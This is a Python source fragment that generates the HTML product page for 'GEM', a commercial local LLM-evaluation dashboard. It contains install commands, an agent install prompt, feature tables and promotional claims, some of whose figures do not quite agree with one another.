            [("08 / 10", True), ("Hosted Turn + Automaton", True), ("Pairs hosted thinking_tokens (gamma_ID = 0) with the loop-free 6 -> 3 Halbwachs synchronous safety controller.", False)],
            [("09 / 10", True), ("Dashboard & Baobab Sunburst", True), ("6-color concentric Sunburst map (Model -> Phase -> Outcome) beside the Model Scoreboard and Discordance Matrix.", False)],
            [("10 / 10", True), ("Repeater, Fuzzer & Models", True), ("Prompt replay (Repeater), NVIDIA garak + 4-layer gem-dashboard vet scanning (Fuzzer), calibration suites (Evals), and model cards.", False)],
        ],
    )
    walkthrough_drawer = dm_drawer(
        "Zero-Download 10-Stop Guided Walkthrough (Understand GEM Before Installing)",
        "<p>Read what each panel of GEM displays before installing, or run the live interactive spotlight tour locally via <code>gem-dashboard tour</code> (Wayland/X11-safe <code>UI_TOUR</code> IPC with zero disturbance to active terminal tabs):</p>"
        + walkthrough_table
        + _cmd_bar("gem-dashboard tour --dwell 4.5"),
        meta="10 Stops · Zero Download",
        hid="gem-walkthrough",
    )
    views_grid = (
        '<div class="shot-grid" data-reveal>' + "".join(shot_cards) + "</div>"
        + '<div class="mt-20">' + walkthrough_drawer + "</div>"
        + '<p class="sec-note mt-14">Licensed GEM Pro media bundles include full-resolution screencasts (<code>gem_entry019_small_models_live.mp4</code>, <code>gem_entry020_functiongemma_lora_live.mp4</code>, and <code>gem_entry021_absorb_and_live_fix.mp4</code>).</p>'
        + '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Inspect Sample Executive Audit PDF {ARROW}</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SARIF)}" target="_blank" rel="noopener noreferrer">Inspect Sample SARIF 2.1.0 JSON {ARROW}</a>'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">GEM Pro &amp; 48-Hour Audit Sprint {ARROW}</a>'
        "</div>"
    )

    install_block = (
        '<div class="os-download-grid" aria-label="GEM v2.8.0 native operating system installers">'
        '<article class="os-card accent-blue">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("linux", 26)}</span>'
        '<div><h3 class="os-card-title">Linux</h3><span class="os-card-sub">Ubuntu / Debian &middot; GTK3</span></div>'
        "</div>"
        '<p class="os-card-desc">Native GTK3, VTE 2.91, and Cairo desktop package with 26 views and SHA-384 receipt.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=linux" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>License GEM Pro (Linux)</span></a>'
        f'<div class="os-meta-links"><span>v2.8.0</span><a href="{esc(SAMPLE_AUDIT_SHA384)}" target="_blank" rel="noopener noreferrer">SHA-384</a><a href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Intel Paper</a></div>'
        "</article>"
        '<article class="os-card accent-black">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("macos", 26)}</span>'
        '<div><h3 class="os-card-title">macOS</h3><span class="os-card-sub">Universal arm64 + x64 &middot; Swift</span></div>'
        "</div>"
        '<p class="os-card-desc">Native Swift, SwiftUI, and Darwin forkpty launcher paired with the licensed Python CLI.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=macos" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>Get GEM Pro (macOS)</span></a>'
        f'<div class="os-meta-links"><span>v2.8.0</span><a href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample PDF</a><a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Licenses</a></div>'
        "</article>"
        '<article class="os-card accent-pink">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("windows", 24)}</span>'
        '<div><h3 class="os-card-title">Windows</h3><span class="os-card-sub">Windows x64 &middot; C# .NET 8 WPF</span></div>'
        "</div>"
        '<p class="os-card-desc">Native C# WPF and Win32 ConPTY workbench plus Docker and offline Ed25519 .lic kit.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=windows" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>Get GEM Pro (Windows)</span></a>'
        f'<div class="os-meta-links"><a href="{esc(SAMPLE_AUDIT_SARIF)}" target="_blank" rel="noopener noreferrer">SARIF 2.1.0</a><a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Enterprise</a></div>'
        "</article>"
        '<article class="os-card accent-blue">'
        '<div class="os-card-head">'
        f'<span class="os-icon-badge">{_os_icon_svg("python", 26)}</span>'
        '<div><h3 class="os-card-title">Python CLI</h3><span class="os-card-sub">All OS &middot; Python 3.10+</span></div>'
        "</div>"
        '<p class="os-card-desc">Pure stdlib CLI wheel with 78+ subcommands, signed .gempack models, and 60s --quickstart.</p>'
        f'<a class="os-dl-btn" href="{esc(BUY_PORTAL)}/?os=python" target="_blank" rel="noopener noreferrer">{_os_icon_svg("download", 16)}<span>Get GEM Pro (.whl)</span></a>'
        f'<div class="os-meta-links"><a href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Audit PDF</a><a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Pro Packs</a></div>'
        "</article>"
        "</div>"
        '<div class="gem-os-tabs" role="tablist" aria-label="Operating system install commands">'
        f'<button type="button" class="filter-pill is-active" role="tab" aria-selected="true" data-gem-os="linux">{_os_icon_svg("linux", 16)}<span>Linux (GTK3)</span></button>'
        f'<button type="button" class="filter-pill" role="tab" aria-selected="false" data-gem-os="macos">{_os_icon_svg("macos", 16)}<span>macOS (Swift)</span></button>'
        f'<button type="button" class="filter-pill" role="tab" aria-selected="false" data-gem-os="windows">{_os_icon_svg("windows", 15)}<span>Windows (WPF)</span></button>'
        f'<button type="button" class="filter-pill" role="tab" aria-selected="false" data-gem-os="python">{_os_icon_svg("python", 16)}<span>Python CLI</span></button>'
        "</div>"
        '<div class="gem-panel" data-gem-os-panel="linux">'
        "<p><strong>Ubuntu / Debian native GTK3 + Bicameral OS (<code>v2.8.0 Pro / v2.7.0 Core</code>):</strong> Ships 11 zero-heap C99 hardware-interlock kernels (<code>11/11</code> ASan/UBSan <code>-Werror</code>), offline Ed25519 <code>.lic</code> enforcement, signed <code>.gempack</code> Pro model packs, <code>425/425</code> passing tests, and <code>caustic install-desktop</code>.</p>"
        + _cmd_bar("sha384sum -c SHA384SUMS.bundle.txt && gem-dashboard license install gem_pro.lic && gem-dashboard os-llm --quickstart")
        + f'<div class="cta-row mt-14"><a class="os-dl-btn-inline" href="{esc(BUY_PORTAL)}/?os=linux" target="_blank" rel="noopener noreferrer">{_os_icon_svg("linux", 16)}<span>License Linux Pro Bundle</span>{_os_icon_svg("download", 15)}</a><a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Preprint (bicameral-llm-os)</a><a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Executive Audit PDF</a></div>'
        "</div>"
        '<div class="gem-panel" data-gem-os-panel="macos" hidden>'
        "<p><strong>Apple macOS Universal (arm64 + x86_64) native Swift + AppKit + Darwin forkpty:</strong> Built from <code>native/macos/</code> with Homebrew Cask spec (<code>gem-dashboard.rb</code>), Dual-Layer Diagnostic Inspector, Supply-Chain Vetter, and Mid-Thought Preemption.</p>"
        + _cmd_bar("gem-dashboard license install gem_pro.lic && gem-dashboard audit-pack --pdf executive_audit_report.pdf")
        + f'<div class="cta-row mt-14"><a class="os-dl-btn-inline" href="{esc(BUY_PORTAL)}/?os=macos" target="_blank" rel="noopener noreferrer">{_os_icon_svg("macos", 16)}<span>License macOS Pro Bundle</span>{_os_icon_svg("download", 15)}</a><a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Audit PDF</a><a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer">Publications &amp; Proofs</a></div>'
        "</div>"
        '<div class="gem-panel" data-gem-os-panel="windows" hidden>'
        "<p><strong>Windows x64 native C# .NET 8 WPF + Win32 ConPTY:</strong> Built from <code>native/windows/</code> and <code>packaging/gem_windows.iss</code> alongside Scoop (<code>gem-dashboard.json</code>) and WinGet (<code>packaging/winget/manifests</code>) manifests.</p>"
        + _cmd_bar("gem-dashboard license install gem_pro.lic && gem-dashboard vet --gguf candidate.gguf --json")
        + f'<div class="cta-row mt-14"><a class="os-dl-btn-inline" href="{esc(BUY_PORTAL)}/?os=windows" target="_blank" rel="noopener noreferrer">{_os_icon_svg("windows", 15)}<span>License Windows Pro Bundle</span>{_os_icon_svg("download", 15)}</a><a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SARIF)}" target="_blank" rel="noopener noreferrer">Sample SARIF 2.1.0</a><a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Enterprise Air-Gap</a></div>'
        "</div>"
        '<div class="gem-panel" data-gem-os-panel="python" hidden>'
        "<p><strong>GEM v2.8.0 Pro Python CLI:</strong> Python 3.10+, zero required third-party dependencies, <code>425/425</code> tests, <code>gem-dashboard evaluate</code>, <code>license</code>, <code>pro-pack</code>, <code>audit-pack</code>, <code>ptq-audit --base-free</code>, <code>os-llm --quickstart</code>, <code>vet</code>, <code>attest</code>, and <code>15</code> bundled SymPy <code>proofs/</code>.</p>"
        + _cmd_bar("gem-dashboard license status --json && gem-dashboard pro-pack list --json && gem-dashboard os-llm --quickstart")
        + f'<div class="cta-row mt-14"><a class="os-dl-btn-inline" href="{esc(BUY_PORTAL)}/?os=python" target="_blank" rel="noopener noreferrer">{_os_icon_svg("python", 16)}<span>License Python CLI Bundle</span>{_os_icon_svg("download", 15)}</a><a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Audit PDF</a><a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SHA384)}" target="_blank" rel="noopener noreferrer">SHA-384 Receipts</a></div>'
        "</div>"
        '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">GEM Pro, Team &amp; Enterprise Portal</a>'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}/audit-sprint-offer.pdf" target="_blank" rel="noopener noreferrer">48-Hour Audit Offer PDF</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Executive Audit PDF</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SARIF)}" target="_blank" rel="noopener noreferrer">Sample SARIF 2.1.0 JSON</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SHA384)}" target="_blank" rel="noopener noreferrer">Verify Sample SHA-384</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Bicameral OS Preprint</a>'
        "</div>"
    )

    kits_block = (
        '<div class="filter-pills mb-14" role="group" aria-label="Hardware-matched starter kits">'
        '<button type="button" class="filter-pill" data-gem-kit="replay" aria-pressed="false">Zero-Download Replay (0 GB)</button>'
        '<button type="button" class="filter-pill is-active" data-gem-kit="laptop" aria-pressed="true">Compact 3-Family Laptop (~6.5 GB)</button>'
        '<button type="button" class="filter-pill" data-gem-kit="full" aria-pressed="false">Full OMR Research Kit (~15 GB)</button>'
        "</div>"
        '<div class="gem-panel" data-gem-kit-panel="replay" hidden>'
        "<p><strong>Zero API keys, 0 GB download:</strong> Replays all 5 verified Operational Metacognition runs (F9 wake-up, 81:0 cross-vendor rescue, 3-family stereo trap, code witness, conformal NO_TRADE silence) with full SHA-384 verification.</p>"
        + _cmd_bar("gem-dashboard demo && gem-dashboard stats && gem-dashboard audit")
        + "</div>"
        '<div class="gem-panel" data-gem-kit-panel="laptop">'
        "<p><strong>Requires &gt;= 8 GB RAM and &gt;= 10 GB disk:</strong> Three distinct vendor families (Google <code>gemma4:e2b</code>, Alibaba <code>qwen3.5:4b</code>, IBM <code>granite4:3b</code>) so peers do not share the same blind spots.</p>"
        + _cmd_bar("ollama pull gemma4:e2b && ollama pull qwen3.5:4b && ollama pull granite4:3b && gem-dashboard doctor")
        + "</div>"
        '<div class="gem-panel" data-gem-kit-panel="full" hidden>'
        "<p><strong>Requires &gt;= 16 GB RAM and &gt;= 20 GB disk:</strong> Adds NVIDIA Mamba-2 Hybrid SSM (<code>nemotron-3-nano:4b</code>) and Mistral dense target (<code>ministral-3:8b</code>) for full Entry 023 and Entry 024 replication.</p>"
        + _cmd_bar("ollama pull gemma4:e2b && ollama pull qwen3.5:4b && ollama pull nemotron-3-nano:4b && ollama pull ministral-3:8b")
        + "</div>"
    )

    prompt_block = (
        '<div class="gem-prompt-box">'
        '<div class="gem-prompt-head">'
        "<span>6-Phase AI Agent Installation, Safety Test &amp; Optimization Prompt (INSTALL_PROMPT.md)</span>"
        '<button type="button" class="btn-inline-sm" data-copy-prompt="install">Copy prompt</button>'
        "</div>"
        '<pre class="gem-prompt-pre"><code>Install, verify, safety-test, and optimize your licensed GEM bundle from https://buy.nuclide-research.com on this machine. Follow every step in order, do not skip failed checks, do not invent metrics, and never commit API keys or secrets into git.\n'
        "1. Preflight OS, Python &gt;= 3.10, RAM, disk, GPU/CPU, and Ollama.\n"
        "2. Verify SHA384SUMS.txt, install the wheel, and register your offline Ed25519 key (gem-dashboard license install gem_pro.lic).\n"
        "3. Match hardware to 0 GB, 6.5 GB, or 15 GB 3-family starter kit and install signed Pro Packs (gem-dashboard pro-pack list).\n"
        "4. Run doctor, unit tests, GUI self-test, 15 proofs, demo, taint proxy, Frontier Lab 5-engine demo, stereo claims, AST sandbox check, and audit-pack.\n"
        "5. Run gem-dashboard optimize --apply-kit --record-session --json, live steer or sweep, and grounded zoe-ask.\n"
        "6. Report ONLY exact measured outputs and launch command (gem-dashboard gui).</code></pre>"
        "</div>"
    )

    gem_faq_items = [
        dm_drawer(
            title,
            '<p>Paste this prompt into Claude, Gemini, Codex, Antigravity, Kimi, or Cursor:</p>'
            f'<div class="cta-row"><button type="button" class="btn-inline-sm" data-copy-prompt="{esc(fid)}">Copy FAQ prompt</button></div>',
            hid=fid,
        )
        for fid, title in GEM_FAQ_TITLES
    ]
    for g_idx, (gq, ga) in enumerate(GEO_FAQS.get("gem", []), start=1):
        gem_faq_items.append(
            dm_drawer(
                f"{len(GEM_FAQ_TITLES) + g_idx}. {gq}",
                f"<p>{esc(ga)}</p>",
                hid=f"faq-gem-geo-{g_idx}",
            )
        )
    mid_faq = (len(gem_faq_items) + 1) // 2
    faq_drawers = (
        '<div class="faq-grid-2">'
        f'<div class="faq-col">{"".join(gem_faq_items[:mid_faq])}</div>'
        f'<div class="faq-col">{"".join(gem_faq_items[mid_faq:])}</div>'
        "</div>"
    )

    layers_table = _render_table(
        ["Layer", "Signal Observed Inside GEM", "Failure Caught Live in Entry 022-024"],
        [
            [("L6 Weights / Patch", True), ("Post-quantization cosine survival cos(dW)", False), ("Caught 4-bit Q4_0 LoRA erasure (cos = 0.091); mixed F16 fixed to 0.99997 (12:0 solo)", False)],
            [("L5 22-Layer Brain", True), ("Internal layer-wise Logit Lens sharpness Phi_4", False), ("True facts hit Phi_4 = 0.396 vs fabricated name slots at A_tau = 0, p1 = 0.033", False)],
            [("L4 Pink Logprobs", True), ("Raw streaming tokens, top-10 runner-ups, A_tau, Phi_4", False), ("Single-pass 1 - Phi_4 beat K = 4 Nature SE +14.85 AUROC pts on MMLU-Pro", False)],
            [("L3 0-Peer Shake", True), ("4x T = 0.7 perturbation story-fracture seismograph", False), ("Caught 7/8 fake traps (95.3% fracture) and 10/12 wrong answers with zero peers", False)],
            [("L2 3-Family Stereo", True), ("Prompt-Subtracted Novel-Token Jaccard (F13) & VPIN", False), ("Lifted stereo rescue 4/8 -> 8/8; VPIN hit 0.9688 AUROC on TruthfulQA + MMLU", False)],
            [("L1 Dominator CLR", True), ("Cooper-Harvey-Kennedy immediate dominator taint", False), ("Cut multi-turn hallucination snowballs 83.3% to 100.0% across models", False)],
        ],
    )

    optics_table = _render_table(
        ["Blue Chart Region", "Visual Element", "Live Diagnostic Meaning"],
        [
            [("Caustic Rays & Glow", False), ("Focused light rays + A_tau / Phi_4 readout", False), ("Tight focus (A_tau = 1, Phi_4 >= 0.90) means settled winner; scattered rays signal contention", False)],
            [("Probability Simplex", False), ("Vertical bars across amber [tau_min, tau_max] band", False), ("Multiple bars rising inside the amber band mark active competing hypotheses", False)],
            [("Trajectory & VPIN", False), ("A_tau sparkline, dashed OLS slope/R2, VPIN meter", False), ("Negative OLS slope = calming uncertainty; VPIN > 0.5 flags cross-family disagreement", False)],
            [("Halbwachs 6 -> 3", False), ("Three state circles C0 (ready), C1 (escalated), C2 (contained)", False), ("Active circle highlights live state; strict pre(state) prevents same-turn feedback loops", False)],
            [("Observers O1..O4", False), ("NoTaintedEmit, NoTradeSilence, BoundedContain, CausalPre", False), ("Permanent past-time safety checks verified to 0 violations across 10 reachable pairs", False)],
        ],
    )

    arch_pillars_table = _render_table(
        ["Subsystem", "Role in GEM", "Key Mechanism"],
        [
            [("Deterministic Ledger (Blue)", True), ("Immutable state & optics", False), ("SHA-384 hash-chained events.jsonl + SQLite WAL; Halbwachs pre(state) one-turn feedback delay", False)],
            [("Session Bus (Black)", True), ("Native execution proxy", False), ("Shared $GEM_SESSION bus capturing CLI/agent traffic (agy, claude, codex) and OpenAI/Ollama calls", False)],
            [("Stochastic Lab (Pink)", True), ("Uncertainty & cross-family probes", False), ("Top-k logprobs, cross-vendor racks (Gemma, Qwen, Mistral, Mamba-2), and 270M LoRA coprocessor", False)],
        ],
    )

    arch_bus_diagram = (
        '<pre class="gem-arch-pre"><code>'
        "                            SHARED $GEM_SESSION BUS\n"
        "                    (events.jsonl SHA-384 chain + SQLite WAL)\n"
        "                                       ^\n"
        "            +--------------------------+--------------------------+\n"
        "            |                          |                          |\n"
        "+-----------+------------+ +-----------+------------+ +-----------+------------+\n"
        "| BLUE COLUMN            | | BLACK COLUMN           | | PINK COLUMN            |\n"
        "| Deterministic Ledger   | | Native Terminal &amp; CLI  | | Stochastic Evals / Lab |\n"
        "+------------------------+ +------------------------+ +------------------------+\n"
        "| - Trace ledger &amp; tree  | | - Your shell + AI agent| | - Live tokens/logprobs |\n"
        "| - Diagnostics canvas:  | |   (agy, claude, codex) | | - Multi-vendor Model   |\n"
        "|   A_tau, Phi_4, OLS    | | - Zero new commands to | |   Rack (Ollama/API/    |\n"
        "| - Synchronous Mealy    | |   learn; tools stream  | |   GGUF)                |\n"
        "|   controller (pre)     | |   automatically into   | | - 270M LoRA Coprocessor|\n"
        "| - Dual-Layer Inspector | |   Blue &amp; Pink panes    | | - Evals / Supply-Chain |\n"
        "|   (Summary + SHA-384)  | | - OpenAI/Ollama proxy  | |   Vet / Preempt gates  |\n"
        "+------------------------+ +------------------------+ +------------------------+"
        "</code></pre>"
    )

    how_gem_works_drawer = dm_drawer(
        "How GEM Works & Mathematical / Security Invariants",
        "<p><strong>GEM (Graphics Environment Manager, LLM-Research-Dashboard)</strong> is a local three-column inference workbench that separates calibrated knowledge from overconfident errors, enforces deterministic synchronous safety gates around stochastic models, and records every event in a SHA-384 hash-chained SQLite ledger.</p>"
        "<h4>Four Core Mechanisms</h4>"
        "<ol>"
        "<li><strong>Shared-UI Session Bus (<code>events.py</code>, <code>storage.py</code>):</strong> Every command you or your AI agent runs in the center Black terminal shares <code>$GEM_SESSION</code>. Each step appends a canonical JSON record chained by <code>prev_sha384 -&gt; event_sha384</code> and mirrors it into SQLite WAL so the Blue and Pink panes update live.</li>"
        "<li><strong>Black-Box + Cross-Family Measurement:</strong> GEM operates without weight access (Theorem 1, <code>gamma_ID = 0</code>). It reads token probabilities (<code>top_logprobs</code>) when available, or pits independent vendor families (Google Gemma, Alibaba Qwen, Mistral, NVIDIA Mamba-2) against each other so models do not share correlated blind spots.</li>"
        "<li><strong>Synchronous Control with <code>pre</code> Delay:</strong> Stochastic LLM outputs never directly steer themselves inside the same turn. GEM runs a loop-free Halbwachs state machine (<code>C0_READY -&gt; C1_ESCALATED -&gt; C2_CONTAINED</code> for routing, and a 5-state <code>5 -&gt; 3</code> quotient kernel for mid-thought preemption) with a strict one-turn <code>pre(state)</code> delay on feedback.</li>"
        "<li><strong>Unified Summary &amp; 50/50 Merge Inspector (<code>plain_interpreter.py</code>, <code>burp_inspector.py</code>, <code>merge_analyzer.py</code>):</strong> Clicking any row presents Layer 1 (Diagnostic Summary, Output Distribution Simplex bars, and inline Peer Compare) above Layer 2 (IMMUTABLE RECORD SHA-384 and expandable Raw JSON) in one unified <code>Summary</code> cockpit, while <code>Merge</code> splits <code>50/50</code> for drag-and-drop multi-trace synthesis with anti-apophenia selective abstention on disjoint rows.</li>"
        "<li><strong>Native Wayland + PipeWire Capture Studio (<code>gem_capture.py</code>, <code>gem_capture_ui.py</code>, <code>gem-capture</code>):</strong> Captures screen/window video via <code>org.freedesktop.portal.ScreenCast</code> muxed with on-device PipeWire sink-monitor audio (auto-follow default sink, explicit sink, or per-app isolation) and optional microphone mixing, live stereo dB meters, crash-resilient fragmented MP4 output, and SHA-384 receipts.</li>"
        "<li><strong>Balma-Fitler VDI/AES Accelerated Presentation Team Studio &amp; GEM-in-PT Live Shell (<code>dri_gem_vdi_opt.c</code>, <code>gem_balma_vdi_opt.py</code>, <code>gem_pt_studio.py</code>, <code>gem_pt2_live_bridge.py</code>, <code>gem_in_pt_shell.py</code>):</strong> Fuses Digital Research GEM optimization primitives (zero-heap C99 <code>GRECT</code> rectangle-list subtraction, double <code>rc_intersect</code> dirty-rect blitting, 24-byte flat <code>OBJECT</code> hit-testing, 16-op <code>vro_cpyfm</code> Slide XOR Diff, and Appendix-F 40-function VDI attribute deduplication) with Presentation Team (<code>56.4x</code> faster MFDB blits at <code>0.21 ms</code>, <code>47.8x</code>-<code>4,364x</code> faster filmstrip updates) and runs GEM itself inside Presentation Team: 6 reactive live visuals (Live + 50/50 Merge, Optics, Automaton, Discordance, 1990 VDI Studio, 16-Bit <code>GEMOBS.ACC</code>), live projection to <code>C:\\PT\\GEMLIVE.PTP</code>, and a clean-room 1,248-byte zero-relocation 8086 <code>INT 0xEF</code> GEM Desk Accessory.</li>"
        "<li><strong>Agent-Navigable GEM + Presentation Team v2.0 Cockpit (<code>gem_agent_pt_lab.py</code>, <code>gem_agent_pt_protocol.py</code>, <code>gem_agent_pt_shell.py</code>, <code>gem_agent_pt_cli.py</code>, <code>gem-agent-pt</code>):</strong> Exposes a 9-visual shared GTK3 + C99 workstation directly to AI agents over an owner-only (<code>0600</code>) local AF_UNIX NDJSON socket with zero pixel guessing: Balma Ch. 2 flat AES <code>OBJECT</code> tree introspection, multi-slide VDI storyboard (Brief, Halbwachs synchronous <code>P'</code> diagrams with <code>pre(state)</code> feedback loops, and side-by-side <code>(a)/(b)</code> proofs), 0-token Kloster <code>A_tau(p)/Phi_4(p)/H(p)</code> Lab Bench + read-only Repo Radar + JSONL/SQLite session loader, programmatic 50/50 Merge cross-family discordance, SHA-384 sealed persistent desk state, vector PDF export, animated live guided tours, <code>0.47-1.16 ms</code> C99 <code>S_XOR_D</code> 720p self-verification, and 12-slide 1990 <code>C:\\PT\\AGYLIVE.PTP</code> (<code>-24.05%</code> VDI dedup) + 1,248-byte <code>AGYOBS.ACC</code> export.</li>"
        "</ol>"
        "<h4>Mathematical &amp; Security Invariants</h4>"
        "<ul>"
        "<li><strong>Calibration vs. Overconfident Error:</strong> Separates surface token fluency (<code>Phi_4_stream</code>) from genuine answer concentration using accessible volume <code>A_tau(p)</code> and quartic sharpness <code>Phi_4(p) = M_4^(1/4)</code>, paired with cross-family Jensen-Shannon disagreement (VPIN) to trigger selective abstention (<code>NO_TRADE</code> / <code>ABSTAIN</code>) when <code>Phi_4 &gt;= 0.85</code> masks a single-model calibration failure.</li>"
        "<li><strong>Loop-Free Synchronous Control:</strong> Enforces a synchronous Halbwachs quotient kernel so stochastic outputs cannot steer control flow within the same turn, while reasoning-trace preemption (<code>COMMIT_EARLY</code>, <code>ABORT_SPIRAL</code>, <code>FALLBACK_FULL</code> with <code>natural_eot_reached</code> vs. <code>max_think_budget_reached</code>) accounts for exact probe overhead (<code>T + c_p * N_p</code>).</li>"
        "<li><strong>Taint &amp; Supply-Chain Defense:</strong> Combines 0-token load-time &amp; GGUF/SVD static scans, Tool VPIN, Dominator CLR firewalls, and Mattern vector clocks with online adaptive conformal inference (ACI) to isolate multi-turn prompt or hallucination taint.</li>"
        "<li><strong>Air-Gapped 47 KB Hardware-Isolated Safety Kernel (x86 &amp; ARM64):</strong> Smaller than the 64 KB RAM in a Commodore 64 with zero dynamic heap (<code>0 B</code>). Boots directly on modern x86 silicon (<code>47.8 KB</code> code, BIOS disk, El Torito ISO, or ELF; <code>12/12</code> hardware self-test; host <code>/boot</code> untouched) and runs natively on ARM64 handhelds including Google Pixel 7 Tensor G2 (<code>35.7 KB</code> EL1 kernel + static binary; <code>12/12</code> self-test in <code>4.6 ms</code>, zero root). Enforces <code>0.38 us</code> command verification (<code>0.385 us</code> p99 under <code>64 MiB</code> load), dead-sensor/mic veto before inference, <code>O(1)</code> instant preemption, hardware <code>CRC-32C</code> link checks, strict read-only ICS/SCADA advisory isolation (zero PLC write authority), and <code>SHA-384</code> audit receipts alongside <code>12</code> zero-swap local models and our <code>2.17 MB</code> Hugging Face LoRA.</li>"
        "<li><strong>Referee-Ready Reproducibility:</strong> Locks pre-registered thresholds and SHA-384 dataset hashes alongside exact McNemar p-values, Holm-Bonferroni corrections, and BCa bootstrap intervals.</li>"
        "</ul>",
        meta="4 Steps · 4 Invariants",
        hid="gem-how-it-works",
    )

    analytics_six_drawer = dm_drawer(
        "What Analytics GEM Shows You (6 Diagnostic Suites)",
        "<ol>"
        "<li><strong>Output Distribution Geometry (<code>optics_canvas.py</code>, <code>gem-dashboard observe</code>, <code>sweep</code>):</strong> Tracks <code>A_tau(p)</code> (Accessible Volume: <code>0</code> support collapse, <code>1</code> unimodal concentration, <code>&gt;= 2</code> multi-modal support), <code>Phi_4(p)</code> (Quartic Sharpness <code>M_4^(1/4)</code>), top-k simplex bars, Shannon entropy <code>H</code>, bandpass <code>K_band</code>, rolling online OLS slope/<code>R^2</code>, and zero-cost offline <code>tau</code> sensitivity sweeps.</li>"
        "<li><strong>Cross-Family Discordance &amp; Hallucination Diagnostics (<code>live_hud.py</code>, <code>research_tools.py</code>, <code>hud</code>, <code>seismograph</code>, <code>claims</code>, <code>shootout</code>):</strong> Measures Cross-Family VPIN to detect overconfident errors (<code>Phi_4 &gt;= 0.85</code> incorrect), renders the Model Evaluation Summary, Discordance Matrix, 0-token Cross-Family Discordance (<code>0 -&gt; 1</code> rescues vs. <code>1 -&gt; 0</code> regressions), 0-Peer Stochastic Fracture, and 3-family Claim Verification.</li>"
        "<li><strong>Open-Weight Supply-Chain &amp; Taint Security (<code>supply_chain_vet.py</code>, <code>gateway.py</code>, <code>frontier_lab.py</code>, <code>vet</code>, <code>taint</code>, <code>proxy</code>, <code>code-check</code>, <code>frontier</code>):</strong> Runs 5-layer Supply-Chain Vetting (Layer 0 pre-load pickle/safetensors/auto_map scan, GGUF/SVD 0-token scan, trigger fuzzer, zero-lineage Tool VPIN, Dominator CLR firewall), multi-turn Dominator CLR + Mattern vector-clock + ACI taint control, AST <code>code-check</code> sandboxing, and Frontier AI Lab checkpoint diffs and red-team audits.</li>"
        "<li><strong>Reasoning-Trace Preemption (<code>cot_preempt.py</code>, <code>preempt</code>):</strong> Separates surface <code>&lt;think&gt;</code> token fluency (<code>Phi_4_stream</code>) from forced-exit answer certainty (<code>A_tau</code>, <code>Phi_4</code>, <code>D_JS</code>, <code>VPIN_k</code>) at prefix checkpoints, tracking <code>COMMIT_EARLY</code>, <code>ABORT_SPIRAL</code>, and <code>FALLBACK_FULL</code> with exact probe-cost accounting (<code>T + c_p * N_p</code>).</li>"
        "<li><strong>Publication-Grade Statistics &amp; Metrics (<code>research_analytics.py</code>, <code>telemetry_stats.py</code>, <code>compare</code>, <code>stats</code>, <code>entropy</code>, <code>export-csv</code>):</strong> Computes exact two-sided McNemar p-values, Holm-Bonferroni FWER correction, BCa 95% bootstrap CIs, AUROC/AURC, Brier deltas, latency quantiles (<code>p50</code>/<code>p95</code>), Vasicek/transfer entropy, and Markdown/LaTeX/CSV exports.</li>"
        "<li><strong>Cryptographic &amp; Reproducibility Verification (<code>cli.py</code>, <code>zoe_bridge.py</code>, <code>preregister</code>, <code>bundle</code>, <code>audit</code>, <code>proofs</code>, <code>zoe-ask</code>):</strong> Freezes pre-registered thresholds and SHA-384 dataset hashes, exports cold-verifiable <code>.tar.gz</code> referee archives, verifies SHA-384 chain integrity and SQLite parity, runs SymPy proofs, and grounds <code>zoe-ask</code> strictly in verified SQLite rows.</li>"
        "</ol>",
        meta="6 Analytics Pillars",
        hid="gem-analytics-6",
    )

    gem_stats = (
        '<div class="rule3-strip" data-reveal>'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">Unified v2.8.1 Multi-Silicon Release</span>'
        '<h3 class="bench-num">421/421 PASS &middot; 12/12 Self-Test</h3>'
        "<p>Zero skipped tests across all suites (47 KB safety kernel, x86 + ARM64 Pixel 7, PTQ Audit, HF Attest, UI_TOUR, GTK3, Swift, WPF, vet).</p>"
